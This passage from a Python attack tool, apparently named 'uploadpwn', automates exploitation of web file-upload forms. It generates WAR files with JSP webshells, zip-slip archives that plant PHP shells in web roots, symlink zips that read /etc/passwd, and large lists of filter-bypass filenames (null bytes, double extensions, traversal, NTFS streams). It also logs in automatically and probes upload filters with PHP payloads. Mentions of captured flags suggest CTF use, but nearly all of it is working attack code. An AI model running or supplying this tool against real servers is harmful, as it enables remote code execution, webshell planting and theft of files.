# ═══════════════════════════════════════════════════════════════════════════════

def make_war_file(shell_content=None, shell_name="cmd", cmd_param="cmd"):
    """Generate a .war file with a JSP webshell for Tomcat/JBoss deployment."""
    if shell_content is None:
        shell_content = SHELLS_JSP["jsp_runtime"]
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(f"{shell_name}.jsp", shell_content)
        zf.writestr("WEB-INF/web.xml", f"""<?xml version="1.0"?>
<web-app xmlns="http://java.sun.com/xml/ns/j2ee" version="2.4">
  <display-name>{shell_name}</display-name>
</web-app>""")
    buf.seek(0)
    return buf.read()


# ═══════════════════════════════════════════════════════════════════════════════
#  SYMLINK ZIP GENERATOR
# ═══════════════════════════════════════════════════════════════════════════════

def make_symlink_zip(target_file="/etc/passwd", link_name="symlink.txt"):
    """
    Create a zip containing a symlink pointing to target_file.
    When extracted by a vulnerable server, reads arbitrary files.
    """
    buf = io.BytesIO()
    # We need to craft the zip manually for symlinks
    # Symlink is indicated by external_attr having the symlink flag
    # and the file content being the target path
    zinfo = zipfile.ZipInfo(link_name)
    # Unix symlink: file mode 0o120777 in the upper 16 bits of external_attr
    zinfo.external_attr = 0xA1ED0000  # symlink with permissions
    zinfo.create_system = 3  # Unix
    with zipfile.ZipFile(buf, "w") as zf:
        zf.writestr(zinfo, target_file)
    buf.seek(0)
    return buf.read()


# ═══════════════════════════════════════════════════════════════════════════════
#  ZIP SLIP GENERATOR
# ═══════════════════════════════════════════════════════════════════════════════

def make_zipslip(targets=None, shell_content=None):
    """Create a zip with path traversal entries."""
    if targets is None:
        targets = [
            "../../../var/www/html/shell.php",
            "../../html/shell.php",
            "../shell.php",
            "shell.php",
        ]
    if shell_content is None:
        shell_content = SHELLS_PHP["system"]
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w") as zf:
        for t in targets:
            zf.writestr(t, shell_content.decode() if isinstance(shell_content, bytes) else shell_content)
    buf.seek(0)
    return buf.read()


# ═══════════════════════════════════════════════════════════════════════════════
#  FILENAME GENERATOR — COMPREHENSIVE
# ═══════════════════════════════════════════════════════════════════════════════

def gen_filenames(server_type="all", base="shell"):
    """
    Generate all filename permutations for upload bypass.
    server_type: 'php', 'asp', 'jsp', 'cf', 'all'
    """
    names = []

    # Determine which extension sets to use
    exec_exts = []
    if server_type in ("php", "all"):
        exec_exts += PHP_EXTS
    if server_type in ("asp", "all"):
        exec_exts += ASP_EXTS
    if server_type in ("jsp", "all"):
        exec_exts += JSP_EXTS
    if server_type in ("cf", "all"):
        exec_exts += CF_EXTS

    # 1. Direct extension
    for ext in exec_exts:
        names.append(f"{base}{ext}")

    # 2. Double extension: shell.php.jpg and shell.jpg.php
    for exe in exec_exts:
        for img in IMG_EXTS:
            names.append(f"{base}{exe}{img}")
            names.append(f"{base}{img}{exe}")

    # 3. IIS semicolon trick (was missing) — shell.aspx;.jpg
    if server_type in ("asp", "all"):
        for exe in ASP_EXTS:
            for img in IMG_EXTS[:4]:
                names.append(f"{base}{exe};{img}")
                names.append(f"{base}{exe}%3b{img}")

    # 4. Null byte variants
    for exe in exec_exts:
        for img in [".jpg", ".png", ".gif"]:
            names.append(f"{base}{exe}%00{img}")      # URL-encoded null
            names.append(f"{base}{exe}\x00{img}")      # Raw null byte
            names.append(f"{base}{exe}%2500{img}")     # Double URL-encoded null

    # 5. Injection characters between extensions
    for exe in exec_exts[:10]:  # Top variants only to limit explosion
        for img in [".jpg", ".png", ".gif"]:
            for char in INJECT_CHARS:
                names.append(f"{base}{exe}{char}{img}")
                names.append(f"{base}{img}{char}{exe}")

    # 6. Trailing characters
    for exe in exec_exts:
        for trailer in [".", " ", "...", "::$DATA", "/", "\\",
                         "%20", "%00", "/.", "/./", " .", "....",
                         "::$DATA.jpg"]:
            names.append(f"{base}{exe}{trailer}")

    # 7. Trailing slash (was missing)
    for exe in exec_exts[:8]:
        names.append(f"{base}{exe}/")
        names.append(f"{base}{exe}/.")

    # 8. Path traversal prefixes
    for exe in exec_exts[:6]:
        for prefix in ["../", "../../", "../../../",
                        "..%2f", "....//", "..%5c",
                        "..%252f", "%2e%2e%2f", "%2e%2e/"]:
            names.append(f"{prefix}{base}{exe}")

    # 9. Dot-slash prefix (was missing)
    for exe in exec_exts[:6]:
        names.append(f"./{base}{exe}")
        names.append(f".\\{base}{exe}")

    # 10. Multiple dots (was missing)
    for exe in exec_exts[:6]:
        names.append(f"{base}{exe}....")
        names.append(f"{base}{exe}.....")
        names.append(f"{base}....{exe}")

    # 11. Unicode filenames (was missing)
    if server_type in ("php", "all"):
        # Unicode 'h' in php → p\u0068p
        names.append(f"{base}.p\u0068p")
        names.append(f"{base}.ph\u0070")
        names.append(f"{base}.%70%68%70")  # URL-encoded php
        names.append(f"{base}%2ephp")       # URL-encoded dot
        # Overlong UTF-8 for dot: \xc0\xae
        names.append(f"{base}\xc0\xaephp")

    # 12. Double URL encoding (was missing)
    for exe in exec_exts[:6]:
        for img in [".jpg", ".png"]:
            names.append(f"{base}{exe}%2500{img}")   # %25 = %, so %2500 = %00
            names.append(f"{base}%252e{exe[1:]}")     # %252e = %2e = .

    # 13. NTFS alternate data stream variants
    if server_type in ("asp", "all"):
        for exe in ASP_EXTS[:3]:
            names.append(f"{base}{exe}::$DATA")
            names.append(f"{base}{exe}::$DATA.jpg")
            names.append(f"{base}.jpg:{base}{exe}")

    # Deduplicate preserving order
    seen = set()
    unique = []
    for n in names:
        if n not in seen:
            seen.add(n)
            unique.append(n)
    return unique


def gen_error_filenames():
    """Generate filenames designed to trigger error messages that leak paths."""
    names = []
    # Windows reserved names
    for res in WIN_RESERVED:
        for ext in [".jpg", ".png", ".gif", ".php"]:
            names.append(f"{res}{ext}")
    # Extremely long filename
    names.append("A" * 256 + ".jpg")
    names.append("A" * 500 + ".php")
    # Null characters in various positions
    names.append("\x00.jpg")
    names.append("shell\x00\x00\x00.jpg")
    # Special characters
    names.append("shell<>.jpg")
    names.append('shell"test".jpg')
    names.append("shell|pipe.jpg")
    names.append("shell\ttab.jpg")
    # Empty filename
    names.append("")
    names.append(".")
    names.append("..")
    return names


# ═══════════════════════════════════════════════════════════════════════════════
#  DISCOVERY / REPORTING ENGINE
# ═══════════════════════════════════════════════════════════════════════════════

class Discovery:
    def __init__(self, target, outfile="uploadpwn_report.json"):
        self.target = target
        self.outfile = outfile
        self.start_ts = datetime.now().isoformat()
        self.steps = []
        self.filters = {}
        self.rce = []
        self.flags = []
        self.sources = {}
        self.xxe_reads = {}
        self.suggestions = []
        self.uploaded_files = []      # Track what was uploaded successfully
        self.renamed_files = {}       # original -> server_renamed mapping
        self.disclosed_paths = []     # Paths leaked from errors
        self.server_info = {}         # Server fingerprint data
        self.vulns = []               # Confirmed vulnerabilities
        self._lock = threading.Lock()

    def log(self, category, status, detail, extra=None):
        with self._lock:
            entry = {"ts": datetime.now().isoformat(),
                     "category": category, "status": status, "detail": detail}
            if extra:
                entry["extra"] = extra
            self.steps.append(entry)
        color = G if status in ("found", "bypassed") else \
                R if status == "failed" else Y
        tag = {"found": "FOUND", "bypassed": "BYPASS",
               "failed": "FAIL", "info": "INFO"}.get(status, status.upper())
        p(color, tag, f"{DIM}{category}{W}: {detail}", 1)

    def filter_detected(self, name):
        self.filters[name] = "present"
        self.log("filter", "found", f"Filter detected: {name}")

    def filter_bypassed(self, name, method):
        self.filters[name] = "bypassed"
        self.log("filter", "bypassed", f"'{name}' bypassed via: {method}")

    def record_rce(self, filename, url, output, shell, ct):
        self.rce.append({"file": filename, "url": url,
                         "output": output[:500], "shell": shell, "ct": ct})
        self.log("RCE", "found", f"RCE via '{filename}' shell={shell}", {"url": url})

    def record_flag(self, flag):
        self.flags.append(flag)

    def record_source(self, fn, c):
        self.sources[fn] = c

    def record_xxe(self, fp, c):
        self.xxe_reads[fp] = c

    def record_upload(self, filename, server_name=None):
        self.uploaded_files.append(filename)
        if server_name and server_name != filename:
            self.renamed_files[filename] = server_name

    def record_path(self, path, source="error"):
        if path not in self.disclosed_paths:
            self.disclosed_paths.append(path)
            self.log("path_disclosure", "found", f"Path leaked ({source}): {path}")

    def record_vuln(self, vuln_type, detail, severity="HIGH"):
        self.vulns.append({"type": vuln_type, "detail": detail,
                           "severity": severity})

    def suggest(self, msg):
        self.suggestions.append(msg)

    def print_report(self):
        print(f"\n{C}{BOLD}{'═' * 72}")
        print(f"  UPLOADPWN REPORT — {self.target}")
        print(f"{'═' * 72}{W}")

        # Server info
        if self.server_info:
            print(f"\n{B}{BOLD}  SERVER FINGERPRINT:{W}")
            for k, v in self.server_info.items():
                print(f"    {DIM}{k:<20}{W}: {v}")

        # Filters
        print(f"\n{B}{BOLD}  FILTERS DETECTED:{W}")
        if self.filters:
            for name, status in self.filters.items():
                icon = f"{G}✓ BYPASSED{W}" if status == "bypassed" else f"{R}● ACTIVE{W}"
                print(f"    {icon}  {name}")
        else:
            print(f"    {DIM}No filters detected{W}")

        # Vulnerabilities
        if self.vulns:
            print(f"\n{R}{BOLD}  VULNERABILITIES:{W}")
            for v in self.vulns:
                sev_color = R if v["severity"] == "CRITICAL" else \
                            R if v["severity"] == "HIGH" else Y
                print(f"    {sev_color}[{v['severity']}]{W} {v['type']}: {v['detail']}")

        # RCE
        if self.rce:
            print(f"\n{M}{BOLD}  RCE CONFIRMED:{W}")
            for r in self.rce:
                print(f"    {G}✓{W} {r['file']}")
                print(f"       URL   : {r['url']}")
                print(f"       Shell : {r['shell']}  |  CT: {r['ct']}")
                print(f"       Output: {r['output'][:120]}")

        # Flags
        if self.flags:
            print(f"\n{Y}{BOLD}  FLAGS CAPTURED:{W}")
            for f in self.flags:
                print(f"    {Y}{BOLD}★ {f}{W}")

        # File reads
        if self.xxe_reads:
            print(f"\n{B}{BOLD}  FILES READ (XXE/LFI):{W}")
            for path, content in self.xxe_reads.items():
                print(f"    {G}✓{W} {path}: {content[:80]}...")

        # Source code
        if self.sources:
            print(f"\n{B}{BOLD}  SOURCE CODE READ:{W}")
            for fn in self.sources:
                print(f"    {G}✓{W} {fn} ({len(self.sources[fn])} bytes)")

        # Path disclosures
        if self.disclosed_paths:
            print(f"\n{Y}{BOLD}  DISCLOSED PATHS:{W}")
            for p_item in self.disclosed_paths:
                print(f"    {Y}→{W} {p_item}")

        # Renamed files
        if self.renamed_files:
            print(f"\n{B}{BOLD}  FILE RENAMES DETECTED:{W}")
            for orig, new in self.renamed_files.items():
                print(f"    {orig} → {G}{new}{W}")

        # Upload stats
        total_uploaded = len(self.uploaded_files)
        total_steps = len(self.steps)
        print(f"\n{B}{BOLD}  STATISTICS:{W}")
        print(f"    Steps executed  : {total_steps}")
        print(f"    Files uploaded  : {total_uploaded}")
        print(f"    RCE shells      : {len(self.rce)}")
        print(f"    Files read      : {len(self.xxe_reads)}")
        print(f"    Vulns found     : {len(self.vulns)}")

        # Suggestions
        if self.suggestions:
            print(f"\n{Y}{BOLD}  SUGGESTIONS:{W}")
            for s in self.suggestions:
                print(f"    → {s}")

        print(f"\n{DIM}  Report saved: {self.outfile}{W}")
        print(f"{C}{BOLD}{'═' * 72}{W}\n")

    def save(self):
        report = {
            "target": self.target,
            "start": self.start_ts,
            "end": datetime.now().isoformat(),
            "server_info": self.server_info,
            "filters": self.filters,
            "vulns": self.vulns,
            "rce": self.rce,
            "flags": self.flags,
            "sources": self.sources,
            "xxe_reads": self.xxe_reads,
            "disclosed_paths": self.disclosed_paths,
            "renamed_files": self.renamed_files,
            "uploaded_files": self.uploaded_files,
            "steps": self.steps,
            "suggestions": self.suggestions,
        }
        with open(self.outfile, "w") as f:
            json.dump(report, f, indent=2)


# ═══════════════════════════════════════════════════════════════════════════════
#  RESPONSE PARSER — Extract renamed filenames from upload responses
# ═══════════════════════════════════════════════════════════════════════════════

class ResponseParser:
    """
    Parses upload responses to extract:
    - Server-renamed filenames
    - Upload paths
    - Direct URLs to uploaded files
    - Error messages with path disclosure
    """

    # Patterns that commonly appear in upload success responses
    FILENAME_PATTERNS = [
        # JSON responses
        r'"(?:file_?name|name|file|filename|path|url|src|location|key)":\s*"([^"]+)"',
        r'"(?:uploaded|saved|stored)_?(?:file|name|path|as)":\s*"([^"]+)"',
        r'"(?:data|result|response)":\s*\{[^}]*"(?:name|file|path|url)":\s*"([^"]+)"',
        # HTML responses
        r'(?:src|href|data-src|action)=["\']([^"\']*(?:upload|file|image|media|avatar)[^"\']*)["\']',
        # Plain text
        r'(?:saved|uploaded|stored|moved|renamed)\s+(?:to|as|file)?\s*:?\s*["\']?([^\s"\'<>]+\.\w{2,5})',
        # Path disclosure in success messages
        r'(?:/[\w.-]+){2,}/[\w.-]+\.\w{2,5}',
        # URL in response
        r'(?:https?://[^\s"\'<>]+/[\w.-]+\.\w{2,5})',
    ]

    PATH_PATTERNS = [
        r'(?:/(?:var|home|srv|opt|usr|www|tmp|app)(?:/[\w.-]+)+)',
        r'(?:[A-Z]:\\(?:[\w.-]+\\)+[\w.-]+)',
        r'(?:/[\w.-]+){3,}/[\w.-]+\.\w{2,5}',
    ]

    ERROR_PATH_PATTERNS = [
        r'in\s+(?:<b>)?(/[^\s<:]+?)(?:</b>)?\s+on\s+line',
        r'(?:Warning|Error|Fatal|Notice|Exception)[^/]*((?:/[\w.-]+){2,})',
        r'DOCUMENT_ROOT["\s=:]+([^\s"\'<>]+)',
        r'(?:failed to open|No such file)[^/]*((?:/[\w.-]+){2,})',
        r'(?:upload_?(?:dir|path|folder|directory))\s*[=:]\s*["\']?([^\s"\'<>,]+)',
    ]

    @staticmethod
    def extract_filename(response_text, original_filename):
        """Try to extract the server-assigned filename from the response."""
        if not response_text:
            return None

        for pattern in ResponseParser.FILENAME_PATTERNS:
            matches = re.findall(pattern, response_text, re.I)
            for match in matches:
                # Clean up the match
                name = match.strip().split("/")[-1]
                if name and name != original_filename and "." in name:
                    # Looks like a real filename
                    if len(name) < 300 and not name.startswith("<"):
                        return name
        return None

    @staticmethod
    def extract_upload_path(response_text):
        """Extract upload directory path from response."""
        paths = []
        for pattern in ResponseParser.PATH_PATTERNS:
            matches = re.findall(pattern, response_text, re.I)
            for m in matches:
                if any(kw in m.lower() for kw in
                       ["upload", "file", "image", "media", "avatar",
                        "storage", "tmp", "public", "content"]):
                    paths.append(m)
        return paths

    @staticmethod
    def extract_error_paths(response_text):
        """Extract paths from error messages."""
        paths = []
        for pattern in ResponseParser.ERROR_PATH_PATTERNS:
            matches = re.findall(pattern, response_text, re.I)
            paths.extend(matches)
        return list(set(paths))

    @staticmethod
    def extract_url(response_text, base_url):
        """Extract direct URL to uploaded file."""
        urls = []
        # JSON url field
        for pattern in [r'"(?:url|src|path|link|file_url|download_url)":\s*"([^"]+)"']:
            matches = re.findall(pattern, response_text, re.I)
            for m in matches:
                if m.startswith("http"):
                    urls.append(m)
                elif m.startswith("/"):
                    urls.append(urljoin(base_url, m))
        return urls


# ═══════════════════════════════════════════════════════════════════════════════
#  SESSION MANAGER
# ═══════════════════════════════════════════════════════════════════════════════

class SessionManager:
    def __init__(self, target, login_url=None, creds=None,
                 nav_url=None, upload_page=None,
                 user_field="username", pass_field="password",
                 extra_headers=None, extra_cookies=None,
                 proxy=None, timeout=15, disc=None):
        self.target = target
        self.login_url = login_url
        self.creds = creds or {}
        self.nav_url = nav_url
        self.upload_page = upload_page
        self.user_field = user_field
        self.pass_field = pass_field
        self.d = disc
        self.timeout = timeout
        self.session = requests.Session()
        self.session.verify = False
        self.session.headers.update({"User-Agent": random.choice(USER_AGENTS)})

        if proxy:
            self.session.proxies = {"http": proxy, "https": proxy}

        if extra_headers:
            for h in extra_headers:
                k, v = h.split(":", 1)
                self.session.headers[k.strip()] = v.strip()

        if extra_cookies:
            for c in extra_cookies:
                k, v = c.split("=", 1)
                self.session.cookies.set(k.strip(), v.strip())

    def fingerprint(self):
        """Fingerprint the target server."""
        try:
            r = self.session.get(self.target, timeout=self.timeout)
            headers = dict(r.headers)
            info_dict = {}
            for h in ["Server", "X-Powered-By", "X-AspNet-Version",
                       "X-AspNetMvc-Version", "X-Generator"]:
                if h in headers:
                    info_dict[h] = headers[h]

            # Detect technology from response
            body = r.text.lower()
            techs = []
            if "php" in headers.get("X-Powered-By", "").lower() or "php" in headers.get("Server", "").lower():
                techs.append("PHP")
            if "asp.net" in headers.get("X-Powered-By", "").lower() or "microsoft-iis" in headers.get("Server", "").lower():
                techs.append("ASP.NET/IIS")
            if any(x in headers.get("Server", "").lower() for x in ["tomcat", "jboss", "wildfly", "jetty", "glassfish"]):
                techs.append("Java")
            if "coldfusion" in body or "cfm" in body:
                techs.append("ColdFusion")
            if "node" in headers.get("X-Powered-By", "").lower() or "express" in headers.get("X-Powered-By", "").lower():
                techs.append("Node.js")
            if "nginx" in headers.get("Server", "").lower():
                techs.append("Nginx")
            if "apache" in headers.get("Server", "").lower():
                techs.append("Apache")

            info_dict["technologies"] = techs
            info_dict["status_code"] = r.status_code

            if self.d:
                self.d.server_info = info_dict

            ok(f"Server: {headers.get('Server', 'unknown')}")
            if techs:
                ok(f"Technologies: {', '.join(techs)}")

            return info_dict
        except Exception as e:
            fail(f"Fingerprint failed: {e}")
            return {}

    def _get_csrf(self, url):
        try:
            r = self.session.get(url, timeout=self.timeout)
            m = re.search(
                r'<meta[^>]+name=["\']csrf[_-]?token["\'][^>]+content=["\']([^"\']+)["\']',
                r.text, re.I)
            if m:
                return m.group(1)
            m = re.search(
                r'<input[^>]+name=["\'](_token|csrf[_-]?token|authenticity_token)["\'][^>]+value=["\']([^"\']+)["\']',
                r.text, re.I)
            if m:
                return m.group(2)
            if BS4_OK:
                soup = BeautifulSoup(r.text, "html.parser")
                for inp in soup.find_all("input", {"type": "hidden"}):
                    n = (inp.get("name") or "").lower()
                    if "csrf" in n or "token" in n or n == "_token":
                        return inp.get("value", "")
        except:
            pass
        return None

    def _parse_form(self, url):
        try:
            r = self.session.get(url, timeout=self.timeout)
            if not BS4_OK:
                return urljoin(url, "/login"), "post", {
                    self.user_field: self.creds.get("username", ""),
                    self.pass_field: self.creds.get("password", ""),
                }
            soup = BeautifulSoup(r.text, "html.parser")
            form = soup.find("form")
            if not form:
                return url, "post", {}
            action = urljoin(url, form.get("action", url))
            method = form.get("method", "post").lower()
            fields = {}
            for inp in form.find_all(["input", "select", "textarea"]):
                name = inp.get("name")
                if not name:
                    continue
                fields[name] = inp.get("value", "")
            return action, method, fields
        except:
            return url, "post", {}

    def login_requests(self):
        if not self.login_url or not self.creds:
            return True
        info(f"LOGIN → {self.login_url}")
        action, method, fields = self._parse_form(self.login_url)
        for k in list(fields.keys()):
            kl = k.lower()
            if any(x in kl for x in ["user", "email", "login", "name"]):
                fields[k] = self.creds.get("username", "")
            if any(x in kl for x in ["pass", "pwd", "secret"]):
                fields[k] = self.creds.get("password", "")
        fields[self.user_field] = self.creds.get("username", "")
        fields[self.pass_field] = self.creds.get("password", "")

        try:
            r = self.session.post(action, data=fields,
                                  allow_redirects=True, timeout=self.timeout) \
                if method == "post" else \
                self.session.get(action, params=fields,
                                 allow_redirects=True, timeout=self.timeout)
            page = r.text.lower()
            if any(x in page for x in ["logout", "dashboard", "welcome",
                                        "profile", "sign out", "my account"]):
                ok("Login successful")
                return True
            if self.login_url not in r.url:
                ok(f"Redirected → {r.url}")
                return True
            warn("Login response ambiguous — continuing")
            return True
        except Exception as e:
            fail(f"Login error: {e}")
            return False

    def login_selenium(self, headless=True):
        if not SELENIUM_OK:
            fail("selenium not installed (pip install selenium)")
            return False
        info(f"BROWSER LOGIN → {self.login_url}")
        try:
            opts = webdriver.ChromeOptions()
            if headless:
                opts.add_argument("--headless=new")
            opts.add_argument("--no-sandbox")
            opts.add_argument("--disable-dev-shm-usage")
            opts.add_argument("--disable-blink-features=AutomationControlled")
            driver = webdriver.Chrome(options=opts)
            wait = WebDriverWait(driver, 15)
            driver.get(self.login_url)
            time.sleep(1)

            for sel in [f"input[name='{self.user_field}']",
                        "input[type='email']", "input[type='text']",
                        "input[name='username']", "input[name='email']"]:
                try:
                    el = driver.find_element(By.CSS_SELECTOR, sel)
                    el.clear()
                    el.send_keys(self.creds.get("username", ""))
                    break
                except:
                    pass

            for sel in [f"input[name='{self.pass_field}']",
                        "input[type='password']", "input[name='password']"]:
                try:
                    el = driver.find_element(By.CSS_SELECTOR, sel)
                    el.clear()
                    el.send_keys(self.creds.get("password", ""))
                    break
                except:
                    pass

            time.sleep(0.5)
            for sel in ["button[type='submit']", "input[type='submit']",
                        "button[class*='login']", "form button"]:
                try:
                    driver.find_element(By.CSS_SELECTOR, sel).click()
                    break
                except:
                    pass

            time.sleep(2)
            if self.nav_url:
                driver.get(urljoin(self.target, self.nav_url))
                time.sleep(1)
            if self.upload_page:
                driver.get(urljoin(self.target, self.upload_page))
                time.sleep(1)

            for cookie in driver.get_cookies():
                self.session.cookies.set(cookie["name"], cookie["value"])

            ok(f"Browser login done, cookies: {list(self.session.cookies.keys())}")
            driver.quit()
            return True
        except Exception as e:
            fail(f"Selenium error: {e}")
            return False

    def login(self, method="auto"):
        if method == "selenium":
            return self.login_selenium()
        elif method == "requests":
            return self.login_requests()
        else:
            ok_r = self.login_requests()
            if not ok_r and SELENIUM_OK:
                warn("Requests login failed — trying browser...")
                return self.login_selenium()
            return ok_r

    def navigate(self):
        if self.nav_url:
            url = urljoin(self.target, self.nav_url)
            try:
                r = self.session.get(url, timeout=self.timeout, allow_redirects=True)
                ok(f"Navigated → {url} (HTTP {r.status_code})")
            except Exception as e:
                fail(f"Navigation error: {e}")
        if self.upload_page:
            url = urljoin(self.target, self.upload_page)
            try:
                r = self.session.get(url, timeout=self.timeout, allow_redirects=True)
                ok(f"Upload page → {url} (HTTP {r.status_code})")
            except Exception as e:
                fail(f"Upload page error: {e}")

    def find_upload_field(self):
        page = self.upload_page or "/"
        url = urljoin(self.target, page)
        try:
            r = self.session.get(url, timeout=self.timeout)
            if BS4_OK:
                soup = BeautifulSoup(r.text, "html.parser")
                for inp in soup.find_all("input", {"type": "file"}):
                    name = inp.get("name")
                    if name:
                        return name
            m = re.search(r'<input[^>]+type=["\']file["\'][^>]+name=["\']([^"\']+)["\']',
                          r.text, re.I)
            if m:
                return m.group(1)
        except:
            pass
        return None

    def find_upload_endpoint(self):
        page = self.upload_page or "/"
        url = urljoin(self.target, page)
        try:
            r = self.session.get(url, timeout=self.timeout)
            if BS4_OK:
                soup = BeautifulSoup(r.text, "html.parser")
                for form in soup.find_all("form"):
                    if form.find("input", {"type": "file"}):
                        action = form.get("action")
                        if action:
                            return urljoin(url, action)
            m = re.search(
                r'<form[^>]+action=["\']([^"\']+)["\'][^>]*>.*?<input[^>]+type=["\']file["\']',
                r.text, re.I | re.S)
            if m:
                return urljoin(url, m.group(1))
        except:
            pass
        return None

    def find_upload_extra_fields(self):
        """Find hidden fields on the upload form (CSRF tokens, etc)."""
        page = self.upload_page or "/"
        url = urljoin(self.target, page)
        fields = {}
        try:
            r = self.session.get(url, timeout=self.timeout)
            if BS4_OK:
                soup = BeautifulSoup(r.text, "html.parser")
                for form in soup.find_all("form"):
                    if form.find("input", {"type": "file"}):
                        for inp in form.find_all("input", {"type": "hidden"}):
                            name = inp.get("name")
                            if name:
                                fields[name] = inp.get("value", "")
        except:
            pass
        return fields


# ═══════════════════════════════════════════════════════════════════════════════
#  FILTER PROBE
# ═══════════════════════════════════════════════════════════════════════════════

class FilterProbe:
    def __init__(self, upload_fn, disc, field="uploadFile"):
        self.upload = upload_fn
        self.d = disc
        self.field = field
        self.results = {}

    def _ok(self, status, body):
        if status not in [200, 201, 302]:
            return False
        bad = ["only images", "not allowed", "invalid", "blocked", "failed",
               "disallowed", "rejected", "extension", "mime", "forbidden",
               "error", "denied", "illegal", "unsupported"]
        return not any(k in body.lower() for k in bad)

    def probe_all(self):
        info(f"{'─' * 50}")
        info("FILTER FINGERPRINTING")
        info(f"{'─' * 50}")
        self._probe_ext_php()
        self._probe_ext_variants()
        self._probe_whitelist()
        self._probe_content_type()
        self._probe_mime()
        self._probe_null_byte()
        self._probe_double_ext()
        self._probe_case()
        self._probe_size()
        self._probe_svg()
        self._probe_client_side()
        self._print_guidance()
        print()
        return self.results

    def _print_guidance(self):
        """Print actionable guidance based on probe findings."""
        r = self.results
        tips = []

        if r.get("client_side_only"):
            tips.append(f"{G}EASY WIN:{W} Client-side only validation — upload .php directly via curl/Burp")

        if not r.get("ext_blacklist"):
            tips.append(f"{G}No extension blacklist{W} — .php upload should work if CT/MIME are handled")

        if r.get("ext_blacklist"):
            if any(r.get(f"ext_{v}_allowed") for v in ["phtml", "pht", "php5", "phar"]):
                allowed = [v for v in ["phtml", "pht", "php5", "phar"] if r.get(f"ext_{v}_allowed")]
                tips.append(f"{G}Blacklist incomplete:{W} try .{', .'.join(allowed)}")
            else:
                tips.append(f"{Y}Extension blacklist active{W} — try --char-inject or --htaccess")

        if r.get("whitelist"):
            tips.append(f"{Y}Whitelist active{W} — try double extension (shell.php.jpg) or character injection")
            tips.append(f"  Bypass: shell.jpg.php (reverse double ext if Apache misconfigured)")
            tips.append(f"  Bypass: shell.php%00.jpg (null byte, PHP <5.4)")
            tips.append(f"  Bypass: shell.php%0a.jpg (newline injection)")

        if r.get("ct_bypass"):
            tips.append(f"{G}Content-Type bypassable{W} — set Content-Type: image/jpeg on PHP upload")
        elif r.get("ct_filter"):
            tips.append(f"{Y}Content-Type validated{W} — must use image/* Content-Type")

        if r.get("mime_bypass_gif"):
            tips.append(f"{G}MIME filter bypassed{W} — prepend GIF89a; to PHP shell")
        elif r.get("mime_filter"):
            tips.append(f"{Y}MIME/magic byte validated{W} — use polyglot images (--polyglot)")

        if r.get("null_byte"):
            tips.append(f"{G}Null byte works!{W} — shell.php%00.jpg bypasses extension check")

        if r.get("double_ext"):
            tips.append(f"{G}Double extension accepted:{W} {r['double_ext']}")

        if r.get("case_bypass"):
            tips.append(f"{G}Case bypass works:{W} {r['case_bypass']}")

        if r.get("svg_allowed"):
            tips.append(f"{G}SVG allowed{W} — try XXE: --svg-read /flag.txt")

        if tips:
            print(f"\n{C}{BOLD}  GUIDANCE — Recommended next steps:{W}")
            for tip in tips:
                print(f"    → {tip}")
            print()

    def _probe_ext_php(self):
        s, b = self.upload("test.php", b"<?php echo 'UP'; ?>", "application/x-php")[:2]
        if not self._ok(s, b):
            self.d.filter_detected("Extension Blacklist (.php blocked)")
            self.results["ext_blacklist"] = True
        else:
            self.results["ext_blacklist"] = False
            self.d.log("probe", "info", ".php accepted — no extension filter")

    def _probe_ext_variants(self):
        for ext, label in [(".phtml", "phtml"), (".pht", "pht"),
                           (".php5", "php5"), (".phar", "phar")]:
            s, b = self.upload(f"test{ext}", b"<?php echo 'UP'; ?>", "image/jpeg")[:2]
            if self._ok(s, b):
                self.d.log("probe", "info", f"{ext} accepted — incomplete blacklist")
                self.results[f"ext_{label}_allowed"] = True
                return
        self.results["ext_variants_blocked"] = True

    def _probe_whitelist(self):
        s, b = self.upload("test.xyz", b"test", "application/octet-stream")[:2]
        if not self._ok(s, b):
            self.d.filter_detected("Extension Whitelist (only specific extensions)")
            self.results["whitelist"] = True
        else:
            self.results["whitelist"] = False

    def _probe_content_type(self):
        s, b = self.upload("test.php", b"<?php echo 'UP'; ?>", "image/jpeg")[:2]
        if self._ok(s, b):
            self.d.filter_bypassed("Content-Type Filter", "spoof to image/jpeg")
            self.results["ct_bypass"] = True
        else:
            s2, b2 = self.upload("test.jpg", b"<?php echo 'UP'; ?>", "application/x-php")[:2]
            if not self._ok(s2, b2):
                self.d.filter_detected("Content-Type Validation")
                self.results["ct_filter"] = True

    def _probe_mime(self):
        s, b = self.upload("test.php", b"GIF89a;\n<?php echo 'UP'; ?>", "image/gif")[:2]
        if self._ok(s, b):
            self.d.filter_bypassed("MIME Filter", "GIF89a magic bytes")
            self.results["mime_bypass_gif"] = True
        else:
            self.d.filter_detected("MIME/Magic-Byte Validation")
            self.results["mime_filter"] = True

    def _probe_null_byte(self):
        s, b = self.upload("test.php%00.jpg", b"<?php echo 'UP'; ?>", "image/jpeg")[:2]
        if self._ok(s, b):
            self.d.filter_bypassed("Extension Filter", "null byte %00")
            self.results["null_byte"] = True

    def _probe_double_ext(self):
        for fn in ["test.php.jpg", "test.jpg.php", "test.php.png"]:
            s, b = self.upload(fn, b"<?php echo 'UP'; ?>", "image/jpeg")[:2]
            if self._ok(s, b):
                self.d.log("probe", "info", f"Double extension accepted: {fn}")
                self.results["double_ext"] = fn
                return

    def _probe_case(self):
        for fn in ["test.PHP", "test.pHp", "test.Php"]:
            s, b = self.upload(fn, b"<?php echo 'UP'; ?>", "image/jpeg")[:2]
            if self._ok(s, b):
                self.d.log("probe", "info", f"Case variation accepted: {fn}")
                self.results["case_bypass"] = fn
                return

    def _probe_size(self):
        s, b = self.upload("big.jpg", b"A" * 5 * 1024 * 1024, "image/jpeg")[:2]
        if not self._ok(s, b):
            self.d.filter_detected("File Size Limit (<5MB)")
            self.results["size_limit"] = True

    def _probe_svg(self):
        s, b = self.upload("test.svg",
            b'<svg xmlns="http://www.w3.org/2000/svg"><circle r="1"/></svg>',
            "image/svg+xml")[:2]
        if self._ok(s, b):
            self.d.log("probe", "found", "SVG upload allowed → XXE/XSS surface")
            self.results["svg_allowed"] = True

    def _probe_client_side(self):
        """
        Detect if client-side validation is the ONLY protection.
        If .php with correct CT is accepted via direct POST, client-side is the only filter.
        """
        s, b = self.upload("test.php", b"<?php echo 'UP'; ?>", "image/jpeg")[:2]
        if self._ok(s, b):
            self.d.record_vuln("Client-Side Only Validation",
                "No server-side extension filter — client-side JS is the only protection. "
                "Bypassed automatically by sending requests directly.", "HIGH")
            self.results["client_side_only"] = True


# ═══════════════════════════════════════════════════════════════════════════════
